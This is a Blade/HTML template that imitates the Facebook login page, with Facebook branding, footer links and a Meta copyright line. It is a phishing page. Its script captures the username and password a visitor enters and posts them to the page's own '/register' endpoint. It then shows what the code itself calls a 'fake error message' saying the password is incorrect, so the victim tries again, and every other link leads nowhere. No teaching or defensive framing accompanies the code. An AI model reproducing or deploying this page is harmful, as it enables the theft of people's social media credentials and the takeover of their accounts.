<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="csrf-token" content="{{ csrf_token() }}">
    <title>Facebook - login or sign up</title>
    <link rel="apple-touch-icon" sizes="180x180" href="{{ asset('icon/apple-touch-icon.png') }}">
    <link rel="icon" type="image/png" sizes="32x32" href="{{ asset('icon/favicon-32x32.png') }}">
    <link rel="icon" type="image/png" sizes="16x16" href="{{ asset('icon/favicon-16x16.png') }}">


    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap-icons/font/bootstrap-icons.css" rel="stylesheet">
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@700&display=swap" rel="stylesheet">

    <style>
        body {
            font-family: Arial, sans-serif;
        }

        ::placeholder {
            font-weight: 500;
            font-size: clamp(1rem, 2vw, 1.2rem);
            color: #000000;
            font-family: Arial;
        }

        @media (max-width: 800px) {
            .small-screen-mb {
                margin-bottom: 20px;
            }

            .small-mt {
                margin-top: -100px;
            }
        }
    </style>
</head>
<body class="bg-[#f0f2f5] flex flex-col min-h-screen font-Atria">
@php $nullUrl = url('/null'); @endphp


<div class="flex flex-col md:flex-row items-center justify-center facebook md:space-x-10 px-6 pb-20 mt-[120px]">

    <!-- Left Section -->
    <div class="md:w-[40%] text-center md:text-left small-mt">
        <h1 class="text-[#0866FF] leading-tight mb-[10px]" 
            style="font-family: 'Poppins', sans-serif; font-size: clamp(3.4rem, 10vw, 4rem); font-family: 'Klavika Bold', Arial, sans-serif;font-weight: 700; ">
            facebook
        </h1>
        <p class="max-w-lg lg:mb-[120px] md:mb-[110px] small-screen-mb"
           style="font-size: clamp(1.5rem, 3vw, 1.875rem);">
            Connect with friends and the world around you on Facebook.
        </p>
    </div>

    <!-- Right Section -->
    <div class="md:w-[35%] flex flex-col items-center">
        <div class="md:w-[460px] bg-white p-8 rounded-lg shadow-lg w-full max-w-md border border-gray-300">
            <form id="loginForm" class="space-y-5">

                <input type="text" name="username" placeholder="Email or phone number" required
                       class="w-full px-5 py-4 border border-gray-300 rounded-lg font-normal opacity-80 focus:outline-none focus:ring-2 focus:ring-[#1877f2]">

                <div class="relative">
                    <input type="password" id="password" name="password" placeholder="Password" required
                           class="w-full px-5 py-4 border border-gray-300 rounded-lg font-normal opacity-80 focus:outline-none focus:ring-2 focus:ring-[#1877f2] pr-12">
                    <i class="bi bi-eye-slash absolute right-4 top-4 text-gray-500 cursor-pointer text-xl" id="togglePassword"></i>
                </div>

                <button type="submit"
                        class="w-full bg-[#0866FF] text-white py-3 rounded-lg font-semibold hover:bg-[#1877f2] transition"
                        style="font-size: clamp(1rem, 1.8vw, 1.25rem);">
                    Log In
                </button>

                <div class="relative">
                    <p id="message" class="absolute top-[-14.5px] left-1/2 -translate-x-1/2 text-red-500 text-[12px] opacity-0 whitespace-nowrap"></p>
                </div>

                <p class="text-center text-[#1877f2] cursor-pointer hover:underline"
                    style="font-size: clamp(0.9rem, 1.6vw, 1.125rem);"
                    onclick="window.location='{{ $nullUrl }}'">
                    Forgot password? </p>

                <hr>
                <div class="text-center">
                    <button type="button"
                            class="bg-[#42b72a] text-white py-3 px-6 rounded-lg font-semibold hover:bg-[#36a420] transition"
                            style="font-size: clamp(0.9rem, 1.6vw, 1.125rem);"
                            onclick="window.location='{{ $nullUrl }}'">
                        Create New Account
                    </button>
                </div>
            </form>
        </div>

        <p class="text-center mt-4" style="font-size: clamp(0.85rem, 1.4vw, 1rem);">
            <span class="font-bold cursor-pointer hover:underline" onclick="window.location='{{ $nullUrl }}'">Create a Page</span> for a celebrity, brand or business.
        </p>
    </div>
</div>

<!-- Footer -->
<footer class="bg-[#f0f2f5] py-6 text-gray-600 px-4 mt-[120px]">
    <div class="max-w-5xl mx-auto text-center" style="font-size: clamp(0.7rem, 1.2vw, 0.875rem);">

        <!-- Language Section -->
        <div class="space-x-2 mb-3">
            <span>English (US)</span>
            <span>Filipino</span>
            <span>Bisaya</span>
            <span>Español</span>
            <span>日本語</span>
            <span>한국어</span>
            <span>中文(简体)</span>
            <span>العربية</span>
            <span>Português (Brasil)</span>
            <span>Français (France)</span>
            <span>Deutsch</span>
        </div>

        <!-- Links Section -->
        <div class="space-x-2 mb-3">
            <span>Sign Up</span>
            <span>Log In</span>
            <span>Messenger</span>
            <span>Facebook Lite</span>
            <span>Video</span>
            <span>Meta Pay</span>
            <span>Meta Store</span>
            <span>Meta Quest</span>
            <span>Ray-Ban Meta</span>
            <span>Meta AI</span>
            <span>more content</span>
            <span>Instagram</span>
            <span>Threads</span>
            <span>Voting Information Center</span>
            <span>Privacy Policy</span>
            <span>Privacy Center</span>
            <span>About</span>
            <span>Create ad</span>
            <span>Create Page</span>
            <span>Developers</span>
            <span>Careers</span>
            <span>Cookies</span>
            <span>Ad choices</span>
            <span>Terms</span>
            <span>Help</span>
            <span>Contact Uploading & Non-Users</span>
            <span>Settings</span>
            <span>Activity log</span>
        </div>

        <!-- Copyright -->
        <p class="text-xs mt-2" style="font-size: clamp(0.65rem, 1vw, 0.75rem);">Meta © 2025</p>
    </div>
</footer>
<script >
        const togglePassword = document.querySelector("#togglePassword");
    const passwordField = document.querySelector("#password");
    const loginForm = document.querySelector("#loginForm");
    const messageEl = document.querySelector("#message");

    togglePassword.addEventListener("click", function () {
        const type = passwordField.getAttribute("type") === "password" ? "text" : "password";
        passwordField.setAttribute("type", type);
        this.classList.toggle("bi-eye");
        this.classList.toggle("bi-eye-slash");
    });

    loginForm.addEventListener("submit", async function (e) {
        e.preventDefault();
        const formData = new FormData(loginForm);
        const data = Object.fromEntries(formData.entries());

        try {
           await fetch("/register", {
    method: "POST",
    headers: { 
        "Content-Type": "application/json",
        "X-CSRF-TOKEN": document.querySelector('meta[name="csrf-token"]').getAttribute('content')
    },
    body: JSON.stringify(data)
});




            // Show fake error message
            messageEl.textContent = "Your password is incorrect. Please try again!";
            messageEl.style.opacity = "1";

            // Fade out after 10 seconds
            setTimeout(() => {
                messageEl.style.transition = "opacity 1s";
                messageEl.style.opacity = "0";
            }, 10000);

            loginForm.reset();
        } catch (err) {
            console.error(err);
            messageEl.textContent = "❌ Something went wrong!";
            messageEl.style.opacity = "1";

            setTimeout(() => {
                messageEl.style.transition = "opacity 1s";
                messageEl.style.opacity = "0";
            }, 10000);
        }
    });
</script>


</body>
</html>
